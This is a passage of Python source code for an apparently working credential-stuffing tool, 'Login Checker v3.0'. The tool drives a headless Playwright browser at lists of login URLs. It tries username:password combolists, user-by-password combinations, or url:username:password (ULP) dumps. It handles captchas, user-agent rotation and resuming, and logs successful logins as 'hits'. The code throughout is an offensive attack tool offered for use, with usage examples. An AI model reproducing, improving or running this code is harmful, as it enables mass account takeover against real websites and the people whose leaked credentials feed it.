        # Write minimal header
        try:
            with open(output_file, 'w') as f:
                if ulp_data:
                    f.write(f"# {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | ULP | {total_valid} URLs | {total_creds:,} creds\n")
                else:
                    f.write(f"# {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} | {total_valid} URLs | {len(credentials):,} creds/URL\n")
        except: pass

    master_results = []
    master_lock = asyncio.Lock()
    url_sem = asyncio.Semaphore(concurrent)

    attack_start = time.time()

    async def attack_with_limit(seq, url_info):
        async with url_sem:
            if SHUTDOWN_REQUESTED:
                return
            # For ULP mode, use per-URL credentials
            url_creds = ulp_data.get(url_info['url'], []) if ulp_data else credentials
            return await attack_single_url(
                browser, url_info, url_creds, ua,
                seq, total_valid, master_results, master_lock,
                max_contexts, chunk_size, output_file
            )

    # Launch all attacks (semaphore limits concurrency)
    tasks = []
    for seq, url_info in enumerate(valid_urls, 1):
        if SHUTDOWN_REQUESTED:
            break
        tasks.append(attack_with_limit(seq, url_info))

    if tasks:
        await asyncio.gather(*tasks, return_exceptions=True)

    attack_elapsed = time.time() - attack_start

    return master_results, attack_elapsed


# ============================================================================
# MAIN
# ============================================================================
async def main():
    global SHUTDOWN_REQUESTED

    try:
        signal.signal(signal.SIGINT, signal_handler)
        signal.signal(signal.SIGTERM, signal_handler)
    except (OSError, AttributeError):
        pass

    parser = argparse.ArgumentParser(
        description="Login Checker v3.0 - Multi Mode + Concurrent URL Attack",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Modes:
  combolist    File username:password pairs
  sniper       File username + file password (all combinations)
  single-user  1 username + password file
  single-pass  Username file + 1 password

Examples:
  python cekin_v3.py -link urls.txt -m combolist -up creds.txt
  python cekin_v3.py -link urls.txt -m sniper -u users.txt -p pass.txt -t 10
  python cekin_v3.py -link urls.txt -m single-user --username admin -p pass.txt
   python cekin_v3.py -link urls.txt -m single-pass -u users.txt --password admin123
  python cekin_v3.py -m ulp -ulp g8.txt
  python cekin_v3.py --resume
  python cekin_v3.py -link urls.txt -m combolist -up creds.txt --scan-only
        """
    )
    parser.add_argument("-link", help="File containing URLs or single URL")
    parser.add_argument("-m", "--mode", choices=list(MODES.keys()),
                        help="Attack mode")
    parser.add_argument("-up", dest="combo_file",
                        help="Combolist file (username:password)")
    parser.add_argument("-ulp", dest="ulp_file",
                        help="ULP file (url:username:password)")
    parser.add_argument("-u", dest="user_file",
                        help="Username file")
    parser.add_argument("-p", dest="pass_file",
                        help="Password file")
    parser.add_argument("--username",
                        help="Single username (for single-user mode)")
    parser.add_argument("--password",
                        help="Single password (for single-pass mode)")
    parser.add_argument("-o", "--output",
                        help="Master output file")
    parser.add_argument("-t", "--threads", type=int, default=MAX_SCAN_THREADS,
                        help=f"Max scan threads / concurrent URLs (default: {MAX_SCAN_THREADS})")
    parser.add_argument("-c", "--chunk", type=int, default=CREDENTIAL_CHUNK_SIZE,
                        help=f"Credentials per chunk (default: {CREDENTIAL_CHUNK_SIZE})")
    parser.add_argument("--ctx", type=int, default=MAX_CONCURRENT_CONTEXTS,
                        help=f"Max contexts per URL (default: {MAX_CONCURRENT_CONTEXTS})")
    parser.add_argument("--headed", action="store_true",
                        help="Run browser in headed mode")
    parser.add_argument("--scan-only", action="store_true",
                        help="Only scan URLs, don't attack")
    parser.add_argument("--skip-scan", action="store_true",
                        help="Skip scanning, attack all URLs directly")
    parser.add_argument("--resume", action="store_true",
                        help="Resume from last saved state")

    args = parser.parse_args()

    # Banner
    print(Fore.MAGENTA + """
╔═══════════════════════════════════════════════════════════════════════╗
║                                                                       ║
║     ██╗      ██████╗  ██████╗ ██╗███╗   ██╗                          ║
║     ██║     ██╔═══██╗██╔════╝ ██║████╗  ██║                          ║
║     ██║     ██║   ██║██║  ███╗██║██╔██╗ ██║                          ║
║     ██║     ██║   ██║██║   ██║██║██║╚██╗██║                          ║
║     ███████╗╚██████╔╝╚██████╔╝██║██║ ╚████║                          ║
║     ╚══════╝ ╚═════╝  ╚═════╝ ╚═╝╚═╝  ╚═══╝                          ║
║                                                                       ║
║         CHECKER v3.0 — Multi Mode + Concurrent Attack                 ║
║         Playwright + Async + Phase Scan + Phase Attack                ║
║                                                                       ║
╚═══════════════════════════════════════════════════════════════════════╝
    """)

    # Handle resume
    if args.resume:
        state = load_resume_state()
        if not state:
            print(Fore.RED + "[!] No resume state found.")
            sys.exit(1)
        print(Fore.CYAN + f"[*] Resuming from saved state...")
        print(Fore.CYAN + f"    Mode: {state.get('mode')}")
        print(Fore.CYAN + f"    URLs remaining: {len(state.get('remaining_urls', []))}")
        # Reconstruct args from state
        args.link = state.get('link_file')
        args.mode = state.get('mode')
        args.combo_file = state.get('combo_file')
        args.ulp_file = state.get('ulp_file')
        args.user_file = state.get('user_file')
        args.pass_file = state.get('pass_file')
        args.username = state.get('username')
        args.password = state.get('password_single')
        args.output = state.get('output')
        args.threads = state.get('threads', MAX_SCAN_THREADS)
        args.chunk = state.get('chunk', CREDENTIAL_CHUNK_SIZE)
        args.ctx = state.get('ctx', MAX_CONCURRENT_CONTEXTS)

    # Interactive mode selection if not specified
    if not args.mode:
        args.mode = interactive_mode_select()

    # Validate -link (not required for ULP mode)
    if args.mode != 'ulp' and not args.link:
        print(Fore.RED + "[!] -link is required (file containing URLs or single URL)")
        sys.exit(1)

    # ULP mode: parse file and handle separately
    ulp_data = None  # dict {url: [creds]}
    if args.mode == 'ulp':
        if not args.ulp_file:
            print(Fore.RED + "[!] Mode ulp butuh -ulp (file url:username:password)")
            sys.exit(1)
        ulp_data = parse_ulp_file(args.ulp_file)

    # Load target URLs (skip for ULP mode — URLs come from the file)
    target_urls = []
    if args.mode != 'ulp':
        if os.path.isfile(args.link):
            target_urls = load_file_lines(args.link)
            print(Fore.CYAN + f"[*] Loaded {len(target_urls)} URLs from file")
        elif args.link.startswith(('http://', 'https://')):
            target_urls = [args.link]
            print(Fore.CYAN + f"[*] Single URL mode: {args.link}")
        else:
            print(Fore.RED + "[!] -link must be a valid file or URL")
            sys.exit(1)

    # If resuming, filter to remaining URLs
    if args.resume:
        resume_state = load_resume_state()
        if resume_state and resume_state.get('remaining_urls'):
            remaining_set = set(resume_state['remaining_urls'])
            target_urls = [u for u in target_urls if normalize_url(u) in remaining_set]
            print(Fore.CYAN + f"[*] Resuming with {len(target_urls)} remaining URLs")

    # Generate credentials based on mode
    print(Fore.CYAN + f"[*] Mode: {args.mode} — {MODES[args.mode]}")
    if args.mode == 'ulp':
        credentials = None
        target_urls = list(ulp_data.keys()) if ulp_data else []
        total_creds = sum(len(v) for v in ulp_data.values()) if ulp_data else 0
        print(Fore.CYAN + f"[*] ULP: {len(target_urls)} URLs, {total_creds:,} total credentials")
    else:
        credentials = generate_credentials(args.mode, args)
        print(Fore.CYAN + f"[*] Total credentials generated: {len(credentials):,}")
    max_threads = args.threads
    chunk_size = args.chunk
    max_contexts = args.ctx

    print(Fore.CYAN + f"[*] Scan threads: {max_threads}")
    print(Fore.CYAN + f"[*] Contexts per URL: {max_contexts}")
    print(Fore.CYAN + f"[*] Chunk size: {chunk_size}")
    print(Fore.CYAN + f"[*] Output file: {args.output or 'auto-generated'}")

    # Initialize
    ua = UserAgentProvider()
    global_start = time.time()
    output_file = args.output or f"master-{args.mode}-{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"

    try:
        async with async_playwright() as p:
            try:
                browser = await p.chromium.launch(
                    headless=not args.headed,
                    args=[
                        '--disable-dev-shm-usage',
                        '--no-sandbox',
                        '--disable-gpu',
                        '--disable-extensions'
                    ]
                )
            except Exception as e:
                print(Fore.RED + f"\n[!] Failed to launch browser: {e}")
                print(Fore.YELLOW + "[!] Try running: playwright install chromium")
                sys.exit(1)

            print(Fore.GREEN + f"\n[*] Browser launched ({'headed' if args.headed else 'headless'} mode)")
            print(Fore.CYAN + f"[*] Started at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
            print(Fore.YELLOW + "[*] Press Ctrl+C to gracefully stop\n")

            # ═══════════════════════════════════════════════
            # PHASE 1: SCAN URLs
            # ═══════════════════════════════════════════════
            if args.mode == 'ulp':
                # ULP mode: URLs come from ulp_data, skip scan
                print(Fore.YELLOW + "[!] ULP mode: skipping URL scan")
                valid_urls = [{"url": u, "sitename": extract_sitename(u), "captcha": False} for u in target_urls]
                skipped_urls = []
                captcha_urls = []
            elif args.skip_scan:
                print(Fore.YELLOW + "[!] Skipping URL scan (--skip-scan)")
                valid_urls = [{"url": normalize_url(u), "sitename": extract_sitename(u), "captcha": False} for u in target_urls]
                skipped_urls = []
                captcha_urls = []
            else:
                valid_urls, skipped_urls, captcha_urls = await scan_urls_concurrent(
                    browser, target_urls, max_threads, ua
                )

            if not valid_urls:
                print(Fore.RED + "\n[!] Tidak ada URL valid yang ditemukan. Semua gagal preflight check.")
                with suppress(Exception):
                    await browser.close()
                return

            # If scan-only, stop here
            if args.scan_only:
                print(Fore.GREEN + "\n[*] Scan-only mode. Tidak melakukan attack.")
                # Save valid URLs to file
                valid_lines = [v['url'] for v in valid_urls]
                if safe_write_file("valid_urls.txt", valid_lines):
                    print(Fore.GREEN + f"[*] Valid URLs saved to: valid_urls.txt ({len(valid_lines)} URLs)")
                if skipped_urls:
                    skipped_lines = [f"{s['url']} | {s['reason']} | {s['error']}" for s in skipped_urls]
                    if safe_write_file("skipped_urls.txt", skipped_lines):
                        print(Fore.YELLOW + f"[*] Skipped URLs saved to: skipped_urls.txt ({len(skipped_lines)} URLs)")
                with suppress(Exception):
                    await browser.close()
                return

            # Save resume state before attack
            resume_state = {
                "mode": args.mode,
                "link_file": args.link,
                "combo_file": args.combo_file,
                "ulp_file": getattr(args, 'ulp_file', None),
                "user_file": args.user_file,
                "pass_file": args.pass_file,
                "username": args.username,
                "password_single": args.password,
                "output": args.output,
                "threads": max_threads,
                "chunk": chunk_size,
                "ctx": max_contexts,
                "remaining_urls": [v['url'] for v in valid_urls],
                "timestamp": datetime.now().isoformat()
            }
            save_resume_state(resume_state)

            # ═══════════════════════════════════════════════
            # PHASE 2: ATTACK ALL VALID URLs CONCURRENTLY
            # ═══════════════════════════════════════════════
            master_results, attack_elapsed = await attack_all_urls_concurrent(
                browser, valid_urls, credentials, ua,
                max_contexts, chunk_size, max_threads=args.threads,
                output_file=output_file, ulp_data=ulp_data
            )

            # Close browser
            with suppress(Exception):
                await browser.close()

    except KeyboardInterrupt:
        pass
    except Exception:
        pass

    global_elapsed = time.time() - global_start

    # ═══════════════════════════════════════════════
    # FINAL SUMMARY
    # ═══════════════════════════════════════════════
    print(Fore.MAGENTA + f"\n{'='*70}")
    print(Fore.MAGENTA + "                         FINAL SUMMARY")
    print(Fore.MAGENTA + f"{'='*70}")
    print(Fore.CYAN + f"  Mode:             {args.mode}")
    print(Fore.CYAN + f"  Total time:       {format_duration(global_elapsed)}")
    print(Fore.CYAN + f"  URLs scanned:     {len(target_urls)}")
    print(Fore.GREEN + f"  URLs attacked:    {len(valid_urls)}")
    if captcha_urls:
        print(Fore.YELLOW + f"  URLs w/ captcha:  {len(captcha_urls)}")
    print(Fore.RED + f"  URLs skipped:     {len(skipped_urls)}")
    print(Fore.GREEN + f"  Total successes:  {len(master_results)}")

    if SHUTDOWN_REQUESTED:
        print(Fore.YELLOW + f"  Note: Process was interrupted early")

    # Show skipped URLs
    if skipped_urls:
        print(Fore.YELLOW + f"\n  Skipped URLs:")
        for item in skipped_urls[:20]:
            print(Fore.YELLOW + f"    - {item['sitename']}: {item['reason']}")
        if len(skipped_urls) > 20:
            print(Fore.YELLOW + f"    ... and {len(skipped_urls) - 20} more")

    # Output file summary
    if os.path.exists(output_file):
        try:
            size = os.path.getsize(output_file)
            hits = sum(1 for line in open(output_file) if line.strip() and not line.startswith('#') and not line.startswith('STUCK:'))
            stuck = sum(1 for line in open(output_file) if line.startswith('STUCK:'))
            print(Fore.GREEN + f"\n  [*] Output: {output_file} ({size:,} bytes)")
            print(Fore.GREEN + f"      {hits} hits | {stuck} stuck")
        except:
            print(Fore.GREEN + f"\n  [*] Output: {output_file}")
    else:
        print(Fore.YELLOW + f"\n  [*] No output generated.")

    # Save skipped
    if skipped_urls:
        skipped_lines = [f"{s['url']} | {s['reason']} | {s['error']}" for s in skipped_urls]
        if safe_write_file("skipped_urls.txt", skipped_lines):
            print(Fore.YELLOW + f"  [*] Skipped URLs saved to: skipped_urls.txt")

    # Clean resume state on completion
    if not SHUTDOWN_REQUESTED:
        clear_resume_state()
        print(Fore.GREEN + f"  [*] Completed successfully.")
    else:
        print(Fore.YELLOW + f"  [*] Interrupted. Use --resume to continue.")

    print(Fore.MAGENTA + f"\n  [*] All tasks completed!")
    print(Fore.CYAN + f"  [*] Finished at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        pass
